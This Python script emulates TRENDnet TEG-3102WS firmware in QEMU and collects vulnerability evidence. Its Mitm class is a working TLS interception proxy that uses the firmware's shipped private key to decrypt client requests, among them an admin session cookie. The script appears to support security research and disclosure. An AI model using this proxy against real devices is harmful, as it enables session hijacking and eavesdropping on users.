#!/usr/bin/env python3
"""Full-system emulation of TEG-3102WS fw v1.00.14 (MIPS32 BE) + TLS evidence capture.

What it does (one QEMU VM, closed at the end):
  1. builds an initramfs = the vendor CPIO (taken verbatim from the firmware, dev nodes kept)
     + a small addon CPIO (/b14/init, pcnet32.ko, mii.ko for the emulated NIC);
  2. boots it on qemu-system-mips -M malta with the Debian 4.19 Malta kernel; /b14/init
     configures eth0, then execs the vendor /init (BusyBox init -> /etc/rc, unmodified);
  3. the vendor rc has started uhttpd on :80/:8000. The addon then runs the vendor's own
     HTTPS start path  `/bin/uhttpd_process_change.sh http_secure Enable`  (the command
     Mercury.snos runs for the CLI `ip http secure server`);
  4. from the host: TLS handshake with the emulated device, certificate fingerprint check,
     HTTPS fetch, and a MITM proxy that uses only the firmware's device.crt/device.key.

Usage: python3 -I emu_tls_run.py --fw-dir <rootfs> --cpio <init.cpio> --work <dir> --out <dir>
"""
import argparse, gzip, hashlib, json, os, re, shlex, shutil, socket, ssl, subprocess as sp, sys, threading, time
from pathlib import Path

GUEST_IP = "10.0.2.15"

GUEST_INIT = r"""#!/bin/sh
# Emulation helper only: brings up the emulated NIC, then hands over to the vendor /init.
export PATH=/bin:/sbin:/usr/bin:/usr/sbin
(
  sleep 3
  echo '[B14:network]'
  insmod /b14/mii.ko
  insmod /b14/pcnet32.ko
  sleep 1
  ifconfig eth0 10.0.2.15 netmask 255.255.255.0 up
  echo '[B14:configured]'
  sleep 20
  echo '[B14:before]'
  ls -l /etc/ssl/certs/
  md5sum /etc/ssl/certs/device.key /etc/ssl/certs/device.crt 2>&1
  netstat -lntup 2>&1 | grep -E 'Proto|:443|:80 |:8000'
  echo '[B14:enable]'
  /bin/uhttpd_process_change.sh http_secure Enable
  sleep 5
  ps 2>&1 | grep '[u]httpd'
  netstat -lntup 2>&1 | grep -E 'Proto|:443|:80 |:8000'
  cat /tmp/HTTP_SECURE_ENABLE.txt 2>&1
  echo '[B14:done]'
) </dev/null >/dev/console 2>&1 &
exec /init
"""


def now():
    return time.strftime("%Y-%m-%dT%H:%M:%S%z")


def newc(name, mode, data=b"", ino=1, nlink=1, rmaj=0, rmin=0):
    f = [ino, mode, 0, 0, nlink, 0, len(data), 0, 0, rmaj, rmin, len(name) + 1, 0]
    out = b"070701" + b"".join(b"%08X" % x for x in f) + name.encode() + b"\0"
    out += b"\0" * (-len(out) % 4)
    out += data + b"\0" * (-len(data) % 4)
    return out


def build_initramfs(cpio, kernels, work):
    addon = newc("b14", 0o040755) + newc("b14/init", 0o100755, GUEST_INIT.encode())
    for i, ko in enumerate(("mii.ko", "pcnet32.ko")):
        addon += newc("b14/" + ko, 0o100644, (kernels / "modules" / ko).read_bytes(), ino=i + 2)
    addon += newc("TRAILER!!!", 0)
    raw = Path(cpio).read_bytes()
    blob = raw + b"\0" * (-len(raw) % 512) + addon
    out = Path(work) / "malta.cpio.gz"
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_bytes(gzip.compress(blob, compresslevel=1, mtime=0))
    return out, hashlib.sha256(raw).hexdigest()


def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


class Mitm:
    """TLS-terminating proxy that presents the firmware's *.trendnet.com certificate/key."""

    def __init__(self, crt, key, up_port, log):
        self.ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        self.ctx.load_cert_chain(crt, key)
        self.up = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        self.up.check_hostname = False
        self.up.verify_mode = ssl.CERT_NONE
        self.sock = socket.socket()
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(("127.0.0.1", 0))
        self.sock.listen(4)
        self.sock.settimeout(60)
        self.port = self.sock.getsockname()[1]
        self.up_port, self.log = up_port, log

    def logline(self, s):
        self.log.write(now() + " " + s + "\n")
        self.log.flush()

    def serve(self):
        try:
            while True:
                c, _ = self.sock.accept()
                self.handle(c)
        except (socket.timeout, OSError):
            return

    def handle(self, c):
        try:
            with c:
                t = self.ctx.wrap_socket(c, server_side=True)
                self.logline("attacker: TLS handshake with client OK, cipher=%s version=%s" % (t.cipher()[0], t.version()))
                req = b""
                while b"\r\n\r\n" not in req:
                    chunk = t.recv(4096)
                    if not chunk:
                        return
                    req += chunk
                for line in req.split(b"\r\n\r\n")[0].split(b"\r\n"):
                    self.logline("attacker: DECRYPTED from client: " + line.decode("latin1"))
                with socket.create_connection(("127.0.0.1", self.up_port), timeout=30) as u:
                    with self.up.wrap_socket(u) as ut:
                        self.logline("attacker: relayed to device over a separate TLS connection (re-encrypted)")
                        ut.sendall(req)
                        total = 0
                        while True:
                            data = ut.recv(65536)
                            if not data:
                                break
                            total += len(data)
                            t.sendall(data)
                        self.logline("attacker: relayed %d response bytes from device to client" % total)
        except Exception as e:  # recorded, never hidden
            self.logline("attacker: error %s: %s" % (type(e).__name__, e))

    def close(self):
        self.sock.close()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--fw-dir", required=True)
    ap.add_argument("--cpio", required=True)
    ap.add_argument("--work", required=True)
    ap.add_argument("--out", required=True)
    ap.add_argument("--kernels", default=os.path.expanduser("~/datasets/kernels/mipseb"))
    ap.add_argument("--timeout", type=int, default=150)
    a = ap.parse_args()
    fw, out = Path(a.fw_dir), Path(a.out)
    out.mkdir(parents=True, exist_ok=True)
    kernels = Path(a.kernels)
    openssl = shutil.which("/usr/bin/openssl") or shutil.which("openssl")
    crt, key = fw / "etc/ssl/certs/device.crt", fw / "etc/ssl/certs/device.key"
    fwder = ssl.PEM_cert_to_DER_cert(re.search(rb"-----BEGIN CERTIFICATE-----.*?-----END CERTIFICATE-----", crt.read_bytes(), re.S).group(0).decode())
    summary = {"start": now(), "host": socket.gethostname(), "steps": [], "firmware_cert_sha256": hashlib.sha256(fwder).hexdigest()}
    runlog = (out / "run.log").open("w", buffering=1)

    def note(*x):
        line = " ".join(str(i) for i in x)
        print(line, file=runlog, flush=True)

    def run(title, args, stdin_null=True, timeout=40):
        note("$ " + shlex.join(args))
        r = sp.run(args, input=b"" if stdin_null else None, capture_output=True, timeout=timeout)
        note("# exit %d" % r.returncode)
        summary["steps"].append({"title": title, "cmd": shlex.join(args), "exit": r.returncode,
                                 "stdout_bytes": len(r.stdout), "stderr": r.stderr.decode("latin1")[:4000]})
        return r

    initrd, cpio_sha = build_initramfs(a.cpio, kernels, a.work)
    kernel = kernels / "vmlinux-4.19.0-21-4kc-malta"
    ports = {}
    while len(set(ports.values())) < 2:
        for g in (80, 443):
            ports[g] = free_port()
    net = "user,id=b14,restrict=on," + ",".join("hostfwd=tcp:127.0.0.1:%d-%s:%d" % (h, GUEST_IP, g) for g, h in ports.items())
    console = out / "console.log"
    cmd = ["qemu-system-mips", "-name", "B14-18-TEG-3102WS-tls", "-M", "malta", "-cpu", "24Kf", "-m", "256M", "-smp", "1",
           "-no-reboot", "-display", "none", "-serial", "file:" + str(console), "-monitor", "stdio",
           "-kernel", str(kernel), "-initrd", str(initrd),
           "-append", "console=ttyS0,115200 rdinit=/b14/init rootfstype=ramfs loglevel=7 panic=0",
           "-netdev", net, "-device", "pcnet,netdev=b14"]
    (out / "qemu.cmd").write_text(shlex.join(cmd) + "\n")
    summary.update({"qemu_cmd": shlex.join(cmd), "vendor_cpio_sha256": cpio_sha,
                    "kernel": str(kernel), "kernel_sha256": hashlib.sha256(kernel.read_bytes()).hexdigest(),
                    "port_forwards": {str(g): h for g, h in ports.items()}, "guest_ip": GUEST_IP})
    others = sorted({int(l.split()[0]) for l in (sp.run(["pgrep", "-a", "qemu-system"], capture_output=True).stdout.decode().splitlines())})
    summary["other_qemu_pids_before"] = others
    note("other qemu-system pids before start:", others)
    mon = (out / "monitor.log").open("wb")
    err = (out / "qemu.stderr.log").open("wb")
    note("starting:", shlex.join(cmd))
    p = sp.Popen(cmd, stdin=sp.PIPE, stdout=mon, stderr=err)
    summary["qemu_pid"] = p.pid
    ok = False
    try:
        t0 = time.monotonic()
        data = b""
        while time.monotonic() - t0 < a.timeout and p.poll() is None:
            data = console.read_bytes() if console.exists() else b""
            if b"[B14:done]" in data or b"Kernel panic" in data:
                break
            time.sleep(0.5)
        ok = b"[B14:done]" in data
        note("guest ready marker seen:", ok, "after %.1fs" % (time.monotonic() - t0))
        time.sleep(2)
        data = console.read_bytes()
        m = re.search(rb"\[B14:configured\].*?\[B14:done\]", data, re.S)
        if m:
            (out / "guest_https_enable.txt").write_bytes(m.group(0).replace(b"\r", b"") + b"\n")

        base = ["curl", "-q", "--noproxy", "*", "-sS", "-i", "--http1.1", "--connect-timeout", "5", "--max-time", "40"]
        p80, p443 = ports[80], ports[443]
        r = run("plain HTTP GET / on the device (baseline)", base + ["-H", "Connection: close", "http://127.0.0.1:%d/" % p80])
        (out / "device_http_index.txt").write_bytes(r.stdout)
        r = run("TLS handshake with the emulated device (openssl s_client)",
                [openssl, "s_client", "-connect", "127.0.0.1:%d" % p443, "-servername", "TEG-3102WS", "-showcerts"])
        (out / "device_s_client.txt").write_bytes(r.stdout + b"\n--- stderr ---\n" + r.stderr)
        served = re.search(rb"-----BEGIN CERTIFICATE-----.*?-----END CERTIFICATE-----", r.stdout, re.S)
        if served:
            der = ssl.PEM_cert_to_DER_cert(served.group(0).decode())
            summary["served_cert_sha256"] = hashlib.sha256(der).hexdigest()
            summary["served_equals_firmware_cert"] = der == fwder
            (out / "served_cert.pem").write_bytes(served.group(0) + b"\n")
            r2 = run("fingerprint of the certificate served by the emulated device",
                     [openssl, "x509", "-in", str(out / "served_cert.pem"), "-noout", "-subject", "-issuer", "-dates", "-fingerprint", "-sha256"])
            (out / "served_cert_info.txt").write_bytes(r2.stdout + r2.stderr)
        r = run("HTTPS GET / on the emulated device", base + ["-k", "-H", "Connection: close", "https://127.0.0.1:%d/" % p443])
        (out / "device_https_index.txt").write_bytes(r.stdout)
        body = r.stdout.partition(b"\r\n\r\n")[2]
        summary["https_body_equals_firmware_www_index"] = body == (fw / "www/index.html").read_bytes()

        # MITM: only the firmware's key/cert, proxy between a client and the device
        log = (out / "mitm_proxy.log").open("w", buffering=1)
        mitm = Mitm(str(crt), str(key), p443, log)
        th = threading.Thread(target=mitm.serve, daemon=True)
        th.start()
        summary["mitm_host_port"] = mitm.port
        note("MITM proxy listening on 127.0.0.1:%d (cert/key = firmware device.crt/device.key)" % mitm.port)
        r = run("victim client -> attacker (MITM) HTTPS, with a session cookie in the request",
                base + ["-k", "-H", "Connection: close", "-H", "Cookie: SID=admin-session-demo-7f3a9c", "https://127.0.0.1:%d/" % mitm.port])
        (out / "victim_via_mitm_index.txt").write_bytes(r.stdout)
        body = r.stdout.partition(b"\r\n\r\n")[2]
        summary["mitm_body_equals_firmware_www_index"] = body == (fw / "www/index.html").read_bytes()
        r = run("certificate a client sees from the attacker (MITM) endpoint",
                [openssl, "s_client", "-connect", "127.0.0.1:%d" % mitm.port, "-servername", "TEG-3102WS"])
        (out / "mitm_s_client.txt").write_bytes(r.stdout + b"\n--- stderr ---\n" + r.stderr)
        served = re.search(rb"-----BEGIN CERTIFICATE-----.*?-----END CERTIFICATE-----", r.stdout, re.S)
        if served:
            der = ssl.PEM_cert_to_DER_cert(served.group(0).decode())
            summary["mitm_served_cert_sha256"] = hashlib.sha256(der).hexdigest()
            summary["mitm_served_equals_firmware_cert"] = der == fwder
        time.sleep(1)
        mitm.close()
        log.close()
    finally:
        if p.poll() is None:
            try:
                p.stdin.write(b"quit\n")
                p.stdin.flush()
                p.wait(timeout=8)
            except Exception:
                p.terminate()
                try:
                    p.wait(timeout=5)
                except Exception:
                    p.kill()
                    p.wait()
        mon.close()
        err.close()
        summary["qemu_exit"] = p.returncode
        summary["guest_ready"] = ok
        after = sorted({int(l.split()[0]) for l in sp.run(["pgrep", "-a", "qemu-system"], capture_output=True).stdout.decode().splitlines()})
        summary["other_qemu_pids_after"] = after
        note("qemu pid", p.pid, "exit", p.returncode, "| qemu-system pids after:", after)
        summary["end"] = now()
        (out / "summary.json").write_text(json.dumps(summary, indent=1) + "\n")
        runlog.close()
    print(json.dumps({k: v for k, v in summary.items() if k != "steps"}, indent=1))
    return 0 if ok else 2


if __name__ == "__main__":
    sys.exit(main())
